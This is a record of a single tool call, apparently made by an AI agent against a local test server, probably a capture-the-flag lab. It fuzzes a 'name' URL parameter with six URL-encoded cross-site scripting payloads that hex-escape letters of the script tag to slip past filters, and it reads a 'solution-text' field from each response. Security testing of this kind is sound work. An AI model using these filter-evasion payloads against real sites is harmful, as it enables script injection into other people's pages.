# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":6,"packet":"GET /page?name={{params(payload)}} HTTP/1.1\r\nHost: 127.0.0.1:32816\r\n\r\n","regexp-match":"solution-text'\u003e([^\u003c]{0,120})|solution-text\"\u003e([^\u003c]{0,120})","variables":{"payload":["%3C%73cript%3Ealert('XSS')%3C/script%3E","%3Cscr%69pt%3Ealert('XSS')%3C/script%3E","%3Cscri%70t%3Ealert('XSS')%3C/script%3E","%3Cscript%3Ealert('XSS')%3C%2Fscript%3E","%3Cs%63ript%3Ealert('XSS')%3C/script%3E","%3Cimg%20src%3Dx%3E"]}},"identifier":"xss_hex_in_tagname"}
```

